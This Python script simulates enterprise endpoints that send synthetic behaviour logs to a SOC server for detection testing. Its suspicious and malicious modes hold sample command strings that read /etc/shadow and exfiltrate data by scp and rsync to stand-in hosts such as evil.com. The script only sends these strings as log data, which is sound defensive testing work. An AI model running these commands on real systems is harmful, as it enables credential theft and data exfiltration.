"""
Client Agent: simulates enterprise endpoints. Sends logs to Central SOC via REST and WebSocket.
Run: python agent.py --server http://localhost:8000 [--ws] [--user USER] [--host HOST]
"""

from __future__ import annotations

import argparse
import asyncio
import json
import logging
import os
import random
import sys
import uuid
from datetime import datetime, timezone
from typing import Any, Dict, List

import httpx

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

DEFAULT_USER = "user-" + str(uuid.uuid4())[:8]
DEFAULT_HOST = "host-" + str(uuid.uuid4())[:8]
SESSION_ID = str(uuid.uuid4())


def _ts() -> str:
    return datetime.now(timezone.utc).isoformat()


def make_event(
    command: str,
    file_path: str | None = None,
    bytes_uploaded: float = 0,
    bytes_downloaded: float = 0,
    privilege_escalation: bool = False,
    root_access: bool = False,
    hour: int | None = None,
) -> Dict[str, Any]:
    h = hour if hour is not None else datetime.now().hour
    return {
        "timestamp": _ts(),
        "user_id": os.environ.get("AGENT_USER", DEFAULT_USER),
        "host_id": os.environ.get("AGENT_HOST", DEFAULT_HOST),
        "session_id": SESSION_ID,
        "event_type": "behavior",
        "command": command,
        "file_path": file_path or f"/home/user/file_{random.randint(1, 20)}",
        "bytes_uploaded": bytes_uploaded,
        "bytes_downloaded": bytes_downloaded,
        "privilege_escalation": privilege_escalation,
        "root_access": root_access,
        "hour": h,
    }


async def send_batch(base_url: str, events: List[Dict], agent_id: str, host_id: str) -> Dict[str, Any]:
    async with httpx.AsyncClient(timeout=30.0) as c:
        r = await c.post(
            f"{base_url}/api/v1/logs/batch",
            json={"events": events, "agent_id": agent_id, "host_id": host_id},
        )
        r.raise_for_status()
        return r.json()


async def run_rest_demo(base_url: str, user: str, host: str) -> None:
    """Send a few normal-ish events via REST."""
    events = [
        make_event("ls -la", hour=10),
        make_event("cat /etc/hosts", file_path="/etc/hosts", hour=10),
        make_event("git pull", bytes_downloaded=1000, hour=11),
    ]
    out = await send_batch(base_url, events, user, host)
    logger.info("REST batch response: %s", out)


async def run_ws_stream(base_url: str, user: str, host: str, events: List[Dict]) -> None:
    """Stream events over WebSocket."""
    ws_url = base_url.replace("http://", "ws://").replace("https://", "wss://")
    try:
        import websockets
    except ImportError:
        logger.error("Install websockets: pip install websockets")
        sys.exit(1)
    async with websockets.connect(f"{ws_url}/ws/logs") as ws:
        for e in events:
            await ws.send(json.dumps({"events": [e], "agent_id": user, "host_id": host}))
            msg = await ws.recv()
            data = json.loads(msg)
            logger.info("WS response: %s", data)
            await asyncio.sleep(0.3)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--server", default="http://localhost:8000")
    ap.add_argument("--ws", action="store_true", help="Use WebSocket instead of REST")
    ap.add_argument("--user", default=DEFAULT_USER)
    ap.add_argument("--host", default=DEFAULT_HOST)
    ap.add_argument("--mode", choices=["normal", "suspicious", "malicious"], default="normal")
    args = ap.parse_args()

    if args.mode == "normal":
        events = [
            make_event("ls -la", hour=10),
            make_event("cd project && make", hour=10),
            make_event("git status", hour=11),
            make_event("cat README", file_path="/project/README", hour=11),
        ]
    elif args.mode == "suspicious":
        events = [
            make_event("ls -la", hour=3),
            make_event("sudo cat /etc/shadow", privilege_escalation=True, hour=3),
            make_event("scp data.db user@external.com:/tmp/", bytes_uploaded=5_000_000, hour=4),
        ]
    else:
        events = [
            make_event("sudo su -", privilege_escalation=True, root_access=True, hour=2),
            make_event("cat /etc/shadow", file_path="/etc/shadow", hour=2),
            make_event("rsync -avz /data/ user@evil.com:/exfil/", bytes_uploaded=50_000_000, hour=3),
        ]

    async def _run():
        if args.ws:
            await run_ws_stream(args.server, args.user, args.host, events)
        else:
            await send_batch(args.server, events, args.user, args.host)
            logger.info("REST batch sent.")

    asyncio.run(_run())


if __name__ == "__main__":
    main()
